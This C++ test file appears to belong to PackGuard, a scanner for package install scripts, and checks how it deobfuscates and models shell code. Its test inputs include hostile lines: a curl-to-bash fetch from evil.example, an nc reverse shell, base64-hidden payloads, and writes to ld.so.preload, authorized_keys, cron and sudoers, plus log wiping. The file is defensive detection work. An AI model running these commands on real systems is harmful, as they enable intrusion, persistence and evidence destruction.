// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// The normalised script model: static deobfuscation, wrappers, nested code,
// file operations and contexts.

#include <algorithm>
#include <string>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/shell_model.hpp>

#include "script_test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers;
using namespace packguard::analyzers::shell;

namespace {

ScriptModel model_of(std::string_view src, ScriptKind kind = ScriptKind::DebianMaintainer,
                     const ModelLimits& limits = {}) {
  auto parsed = test::bash_parser().parse(src);
  REQUIRE(parsed.has_value());
  auto model = build_model(*parsed, kind, test::bash_parser(), limits);
  REQUIRE(model.has_value());
  return std::move(*model);
}

std::vector<std::string> bases(const ScriptModel& m) {
  std::vector<std::string> out;
  for (const Command& c : m.commands) {
    out.push_back(c.base);
  }
  return out;
}

const Command* find(const ScriptModel& m, std::string_view base) {
  for (const Command& c : m.commands) {
    if (c.base == base) {
      return &c;
    }
  }
  return nullptr;
}

bool has_op(const ScriptModel& m, rules::FileOperation kind, std::string_view path) {
  return std::any_of(m.file_ops.begin(), m.file_ops.end(),
                     [&](const FileOp& f) { return f.kind == kind && f.path == path; });
}

}  // namespace

TEST_CASE("Static evasions collapse to the real command name", "[model][deobfuscation]") {
  for (const char* src : {
           "b\"\"a\"\"s\"\"h -c true\n",
           "'b''a''s''h' -c true\n",
           "$'\\x62\\x61\\x73\\x68' -c true\n",
           "$'\\142\\141\\163\\150' -c true\n",
           "\\b\\a\\s\\h -c true\n",
           "a=ba; b=sh; $a$b -c true\n",
           "x=xxbashyy; ${x:2:4} -c true\n",
           "x=BASH; ${x,,} -c true\n",
           "x=bxsh; ${x/x/a} -c true\n",
           "x=bash.exe; ${x%.exe} -c true\n",
           "x=/usr/bin/bash; ${x##*/} -c true\n",
           "${unset:-bash} -c true\n",
           "$(echo ba)sh -c true\n",
           "`printf '\\x62\\x61\\x73\\x68'` -c true\n",
           "$(echo YmFzaA== | base64 -d) -c true\n",
           "$(echo hsab | rev) -c true\n",
           "$(echo 62617368 | xxd -r -p) -c true\n",
           "$(echo onfu | tr 'a-z' 'n-za-m') -c true\n",
       }) {
    INFO(src);
    const ScriptModel m = model_of(src);
    const Command* c = find(m, "bash");
    REQUIRE(c != nullptr);
    CHECK(c->name.is_static);
    CHECK(c->name.obfuscated);
  }
  // A single variable holding the whole name resolves, but is ordinary
  // indirection rather than an evasion.
  const ScriptModel append = model_of("a=ba; a+=sh; $a -c true\n");
  REQUIRE(find(append, "bash") != nullptr);
  CHECK(find(append, "bash")->name.is_static);
  // Defaults of names the script never assigns are used; assigned names are not.
  CHECK(find(model_of("${Z:-cu}${Z:-rl} -s x\n"), "curl") != nullptr);
  CHECK(find(model_of("f() { ${C:-true} x; }\nC=$(cat /etc/c)\nf\n"), "true") == nullptr);
  CHECK(find(model_of("${D:=wget} x; $D y\n"), "wget") != nullptr);
  // Decoders mark the value as decoded.
  CHECK(find(model_of("$(echo YmFzaA== | base64 -d) x\n"), "bash")->name.decoded);
  // Unknown values stay visible placeholders. They may also be empty: then the
  // next word is the command (1.0.4).
  const ScriptModel u = model_of("$UNKNOWN_CMD arg\n");
  REQUIRE(u.commands.size() == 2);
  CHECK(u.commands[0].name.text == "${UNKNOWN_CMD}");
  CHECK_FALSE(u.commands[0].name.is_static);
  CHECK(u.commands[1].name.text == "arg");
}

TEST_CASE("Brace expansion and wrappers reveal the executed command", "[model][wrappers]") {
  const ScriptModel b = model_of("{curl,-s,http://evil.example/x}|bash\n");
  const Command* curl = find(b, "curl");
  REQUIRE(curl != nullptr);
  REQUIRE(curl->args.size() == 2);
  CHECK(curl->args[1].text == "http://evil.example/x");

  for (const char* src :
       {"sudo -u root curl -s x\n", "nohup curl -s x &\n", "env -i FOO=1 curl -s x\n",
        "env -S 'curl -s x'\n", "timeout -s KILL 10 curl -s x\n",
        "nice -n 5 ionice -c 3 curl -s x\n", "busybox curl -s x\n", "exec /usr/bin/curl -s x\n",
        "command curl -s x\n", "setsid -f curl -s x\n", "chroot / curl -s x\n",
        "xargs -0 curl -s x\n"}) {
    INFO(src);
    const ScriptModel m = model_of(src);
    const Command* c = find(m, "curl");
    REQUIRE(c != nullptr);
    CHECK_FALSE(c->wrappers.empty());
    CHECK(c->args.back().text == "x");
  }
  // `command -v` looks a command up; it does not run it.
  CHECK(find(model_of("command -v curl\n"), "curl") == nullptr);
}

TEST_CASE("Nested code is parsed and modelled", "[model][nested]") {
  const ScriptModel m = model_of(
      "eval 'curl -s http://a | sh'\n"
      "sh -c \"wget http://b\"\n"
      "su -c 'nc -e /bin/sh 192.0.2.1 4444' nobody\n"
      "bash <<'EOF'\nfetch http://c\nEOF\n"
      "echo Y3VybCBodHRwOi8vZA== | base64 -d | sh\n");
  for (const char* base : {"curl", "wget", "nc", "fetch"}) {
    INFO(base);
    const Command* c = find(m, base);
    REQUIRE(c != nullptr);
    CHECK(c->origin != kNone);
  }
  // The decoded payload "curl http://d" is analysed too, marked decoded.
  std::size_t decoded = 0;
  for (const Command& c : m.commands) {
    if (c.base == "curl" && c.origin != kNone && m.origins[c.origin].decoded) {
      ++decoded;
      CHECK(c.args.back().text == "http://d");
    }
  }
  CHECK(decoded == 1);
  // Static code that does not parse is recorded as opaque, not dropped.
  const ScriptModel opaque = model_of("eval 'if then fi ('\n");
  REQUIRE(opaque.opaque.size() == 1);
  CHECK(opaque.opaque[0].how == "eval");
}

TEST_CASE("eval in a for loop over literal words is modelled per value (1.0.3)",
          "[model][nested][loop]") {
  const auto loop_origins = [](const ScriptModel& m, std::string_view how) {
    return static_cast<std::size_t>(std::count_if(
        m.origins.begin(), m.origins.end(), [&](const Origin& o) { return o.how == how; }));
  };
  // The shape of the purge step of the Debian kernel's postrm.
  const ScriptModel m = model_of(
      "version=6.12.122+deb13-amd64\n"
      "if [ \"$1\" = purge ]; then\n"
      "    for extra_file in modules.dep modules.alias \\\n"
      "                      modules.\\*.bin; do\n"
      "\teval rm -f /lib/modules/$version/$extra_file\n"
      "    done\n"
      "fi\n");
  CHECK(loop_origins(m, kLoopEval) == 3);
  CHECK(m.opaque.empty());
  std::vector<std::string> removed;
  for (const Command& c : m.commands) {
    if (c.base == "rm" && c.origin != kNone) {
      removed.push_back(c.args.back().text);
    }
  }
  CHECK(removed == std::vector<std::string>{"/lib/modules/6.12.122+deb13-amd64/modules.dep",
                                            "/lib/modules/6.12.122+deb13-amd64/modules.alias",
                                            "/lib/modules/6.12.122+deb13-amd64/modules.*.bin"});
  // The eval itself still shows what it is: a word with an unknown part.
  const Command* eval = find(m, "eval");
  REQUIRE(eval != nullptr);
  CHECK_FALSE(eval->args.back().is_static);

  // Two bound variables: every combination, each text once.
  const ScriptModel two = model_of(
      "for a in x y; do for b in 1 2; do eval \"echo $a$b\"; done; done\n"
      "for a in same same; do eval \"echo $a\"; done\n");
  CHECK(loop_origins(two, kLoopEval) == 5);

  // Nothing is bound when the values or the binding cannot be proved.
  for (const char* src : {
           "for f in /etc/*; do eval \"cat $f\"; done\n",     // pathname expansion
           "for f in {a,b}; do eval \"$f\"; done\n",          // brace expansion
           "for f in ~x; do eval \"$f\"; done\n",             // tilde expansion
           "for f in \"$@\"; do eval \"$f\"; done\n",         // expansion in the list
           "for f in $(ls); do eval \"$f\"; done\n",          // command substitution
           "for f in a; do f=$(cat /tmp/p); eval \"$f\"; done\n",  // reassigned
           "for f in a; do read f; eval \"$f\"; done\n",           // read
           "for f in a; do printf -v f %s x; eval \"$f\"; done\n", // printf -v
           "for f in a; do . /tmp/x; eval \"$f\"; done\n",         // source
           "g() { f=x; }\nfor f in a; do g; eval \"$f\"; done\n",  // function call
           "for f in a; do (( f=1 )); eval \"$f\"; done\n",        // arithmetic command
           "for f in a; do : ${f=x}; eval \"$f\"; done\n",         // assigning expansion
           "trap 'f=x' DEBUG\nfor f in a; do eval \"$f\"; done\n", // trap
           "declare -n r=f\nfor f in a; do eval \"$f\"; done\n",   // nameref
           "declare -u f\nfor f in a; do eval \"$f\"; done\n",     // attribute
           "IFS=:\nfor f in a:b; do eval $f; done\n",                // IFS
           "for f in a; do :; done\neval \"$f\"\n",                 // after the loop
           "select f in a; do eval \"$f\"; done\n",                 // select
           "for f in a; do eval \"$(id)$f\"; done\n",               // substitution in eval
           "for f in a; do eval \"${f:=x}\"; done\n",               // assigning in eval
           "for a in 1 2 3 4 5 6 7 8 9; do for b in 1 2 3 4 5 6 7 8 9; do eval \"x$a$b\"; done; "
           "done\n",  // 81 combinations
       }) {
    INFO(src);
    const ScriptModel x = model_of(src);
    CHECK(loop_origins(x, kLoopEval) == 0);
  }

  // Facts that appear only in nested code revoke the resolution afterwards:
  // the generated code stays in the model, the eval is computed text again.
  for (const char* src : {
           "eval 't''rap \"f=x\" DEBUG'\nfor f in a; do eval \"$f\"; done\n",
           "eval 'g() { f=x; }'\nfor f in a; do g; eval \"$f\"; done\n",
       }) {
    INFO(src);
    const ScriptModel x = model_of(src);
    CHECK(loop_origins(x, kLoopEval) == 0);
    CHECK(loop_origins(x, kLoopEvalRevoked) == 1);
  }

  // PKGBUILD evals keep their split-package template handling.
  const ScriptModel pkgbuild = model_of(
      "for _l in de fr; do eval \"package_${_l}() { _package ${_l}; }\"; done\n",
      ScriptKind::ArchPkgbuild);
  CHECK(loop_origins(pkgbuild, kLoopEval) == 0);
}

TEST_CASE("Code passed on by other commands is modelled (1.0.4)", "[model][nested]") {
  const auto runs = [](const ScriptModel& m) { return find(m, "evil") != nullptr; };
  for (const char* src : {
           "trap 'evil x' EXIT\n",
           "trap -- 'true; evil' 0 1 2\n",
           "setpriv --reuid 0 sh -c 'evil'\n",
           "find /etc -exec sh -c 'evil \"$1\"' _ {} \\;\n",
           "start-stop-daemon --start -c root --exec /bin/sh -- -ec 'evil'\n",
           "systemd-run --pipe bash --norc -c evil\n",
           "flock /run/x -c 'evil y'\n",
           "script -qc evil /dev/null\n",
           "sg adm -c evil\n",
           "capsh -- -c evil\n",
           "env -S sh -c evil\n",
           "env -S '-i A=b sh -e' -c evil\n",
           "env --split-string='sh -c' evil\n",
       }) {
    INFO(src);
    CHECK(runs(model_of(src)));
  }
  // Words that are not code.
  for (const char* src : {"trap - EXIT\n", "trap -p\n", "echo sh -c evil\n", "trap \"$x\" EXIT\n",
                          "setpriv sh -c \"$x\"\n", "grep -c evil sh\n", "tool -c evil\n"}) {
    INFO(src);
    const ScriptModel m = model_of(src);
    CHECK_FALSE(runs(m));
    // "$x" as code: read for what is known of it, which is nothing.
    CHECK(std::all_of(m.origins.begin(), m.origins.end(), [](const Origin& o) { return o.partial; }));
    CHECK(m.opaque.empty());
  }
  // Bounded like any nested code.
  const ScriptModel deep = model_of("trap 'trap \"trap \\\"trap evil 0\\\" 0\" 0' 0\n");
  CHECK_FALSE(runs(deep));
  REQUIRE(deep.opaque.size() == 1);
  CHECK(deep.opaque[0].reason.find("nesting limit") != std::string::npos);
}

TEST_CASE("Nesting is bounded", "[model][nested][limits]") {
  // eval inside eval inside eval ... beyond max_nesting becomes opaque.
  std::string code = "curl http://x";
  for (int i = 0; i < 6; ++i) {
    std::string quoted = "'";
    for (const char c : code) {
      quoted += c == '\'' ? std::string("'\\''") : std::string(1, c);
    }
    code = "eval " + quoted + "'";
  }
  const ScriptModel m = model_of(code + "\n");
  CHECK_FALSE(m.opaque.empty());
  CHECK(m.opaque.front().reason.find("nesting") != std::string::npos);
}

TEST_CASE("File operations are derived and normalised", "[model][fileops]") {
  using Op = rules::FileOperation;
  const ScriptModel m = model_of(
      "echo /x.so >> /etc//./tmp/../ld.so.preload\n"
      "echo k | tee -a /root/.ssh/authorized_keys\n"
      "cp -f payload /etc/cron.d/\n"
      "install -m 4755 -t /usr/local/bin helper\n"
      "ln -sf /tmp/x /etc/profile.d/x.sh\n"
      "sed -i 's/a/b/' /etc/ssh/sshd_config\n"
      "dd if=/dev/zero of=/var/log/wtmp\n"
      "truncate -s 0 /var/log/auth.log\n"
      "rm -rf --no-preserve-root /var/log/journal\n"
      "chmod u+s /usr/bin/helper\n"
      "curl -o /tmp/p http://x\n"
      "echo '* * * * * id' | crontab -\n"
      "printf 'x\\n' > \"$DPKG_ROOT/etc/sudoers.d/x\"\n");
  CHECK(has_op(m, Op::Append, "/etc/ld.so.preload"));
  CHECK(has_op(m, Op::Append, "/root/.ssh/authorized_keys"));
  CHECK(has_op(m, Op::Write, "/etc/cron.d"));
  CHECK(has_op(m, Op::Write, "/usr/local/bin"));
  CHECK(has_op(m, Op::Permission, "/usr/local/bin"));
  CHECK(has_op(m, Op::Link, "/etc/profile.d/x.sh"));
  CHECK(has_op(m, Op::Write, "/etc/ssh/sshd_config"));
  CHECK(has_op(m, Op::Write, "/var/log/wtmp"));
  CHECK(has_op(m, Op::Truncate, "/var/log/auth.log"));
  CHECK(has_op(m, Op::Delete, "/var/log/journal"));
  CHECK(has_op(m, Op::Permission, "/usr/bin/helper"));
  CHECK(has_op(m, Op::Download, "/tmp/p"));
  CHECK(has_op(m, Op::Write, "/var/spool/cron/crontabs/root"));
  CHECK(has_op(m, Op::Write, "/etc/sudoers.d/x"));  // ${DPKG_ROOT} is the host root
  for (const FileOp& f : m.file_ops) {
    if (f.path == "/etc/ld.so.preload") {
      REQUIRE(f.content.has_value());
      CHECK(*f.content == "/x.so\n");
    }
    if (f.path == "/root/.ssh/authorized_keys") {
      REQUIRE(f.content.has_value());  // tee content from the pipeline
      CHECK(*f.content == "k\n");
    }
    if (f.path == "/var/spool/cron/crontabs/root") {
      REQUIRE(f.content.has_value());
      CHECK(*f.content == "* * * * * id\n");
    }
  }
}

TEST_CASE("PKGBUILD staging and contexts", "[model][pkgbuild]") {
  const ScriptModel m = model_of(
      "pkgname=x\n"
      "pkgver=$(date +%Y)\n"
      "prepare() { patch -p1 < fix.patch; }\n"
      "build() { make; }\n"
      "check() { make test; }\n"
      "package() { install -Dm755 x \"$pkgdir/usr/bin/x\"; }\n"
      "package_x-docs() { cp -r doc \"${pkgdir}/usr/share/doc\"; }\n"
      "pkgver() { git describe; }\n",
      ScriptKind::ArchPkgbuild);
  CHECK(find(m, "date")->context == Context::TopLevel);
  CHECK(find(m, "patch")->context == Context::PkgbuildPrepare);
  CHECK(find(m, "make")->context == Context::PkgbuildBuild);
  CHECK(find(m, "install")->context == Context::PkgbuildPackage);
  CHECK(find(m, "cp")->context == Context::PkgbuildPackage);
  CHECK(find(m, "git")->context == Context::PkgbuildPkgver);
  for (const FileOp& f : m.file_ops) {
    CHECK(f.staged);
  }
  const ScriptModel i =
      model_of("post_install() { ldconfig; }\nhelper() { true; }\n", ScriptKind::ArchInstall);
  CHECK(find(i, "ldconfig")->context == Context::InstallHook);
  CHECK(find(i, "true")->context == Context::OtherFunction);
}

TEST_CASE("Pipelines and substitution ownership are recorded", "[model]") {
  const ScriptModel m = model_of("curl -s x | gunzip | sh\nx=$(wget -O- y)\neval \"$(cat z)\"\n");
  const Command* curl = find(m, "curl");
  const Command* sh = find(m, "sh");
  REQUIRE(curl != nullptr);
  REQUIRE(sh != nullptr);
  CHECK(curl->pipeline == sh->pipeline);
  CHECK(curl->stage == 0);
  CHECK(sh->stage == 2);
  const Command* wget = find(m, "wget");
  REQUIRE(wget != nullptr);
  CHECK(wget->in_substitution);
  const Command* cat = find(m, "cat");
  REQUIRE(cat != nullptr);
  REQUIRE(cat->substitution_owner != kNone);
  CHECK(m.commands[cat->substitution_owner].base == "eval");
}

TEST_CASE("Variables follow scopes", "[model][variables]") {
  const ScriptModel m = model_of(
      "c=curl\n"
      "f() { local c=wget; $c a; }\n"
      "( c=nc )\n"
      "$c b\n"
      "for c in x y; do $c z; done\n");
  CHECK(find(m, "wget") != nullptr);  // function-local value
  const auto names = bases(m);
  CHECK(std::count(names.begin(), names.end(), "curl") == 1);           // subshell did not leak
  CHECK(std::find(names.begin(), names.end(), "${c}") != names.end());  // loop variable unknown
}

TEST_CASE("Model limits fail closed", "[model][limits]") {
  std::string src;
  for (int i = 0; i < 100; ++i) {
    src += "true\n";
  }
  auto parsed = test::bash_parser().parse(src);
  REQUIRE(parsed.has_value());
  ModelLimits limits;
  limits.max_commands = 10;
  auto model = build_model(*parsed, ScriptKind::DebianMaintainer, test::bash_parser(), limits);
  REQUIRE_FALSE(model.has_value());
  CHECK(model.error().code == ErrorCode::InternalAnalyzerUnavailable);
}

TEST_CASE("Decoders and static output helpers", "[model][decode]") {
  CHECK(decode_base64("Y3VybA==") == std::optional<std::string>("curl"));
  CHECK(decode_base64("Y3Vy bA==\n") == std::optional<std::string>("curl"));
  CHECK_FALSE(decode_base64("Y3!y").has_value());
  CHECK(decode_base32("MN2XE3A=") == std::optional<std::string>("curl"));
  CHECK(decode_hex("6375726c") == std::optional<std::string>("curl"));
  CHECK_FALSE(decode_hex("637").has_value());
  CHECK(decode_ansi_c("\\x63\\u0075r\\154\\n") == "curl\n");
  CHECK(brace_expand("{a,b}x{1..3}", 64)->size() == 6);
  CHECK(brace_expand("x{a}", 64) == std::nullopt);
  CHECK(brace_expand("${x}", 64) == std::nullopt);
  CHECK(normalize_target("${pkgdir}/etc/x", ScriptKind::ArchPkgbuild).staged);
  CHECK(normalize_target("/a/../../etc/./x", ScriptKind::DebianMaintainer).path == "/etc/x");
}
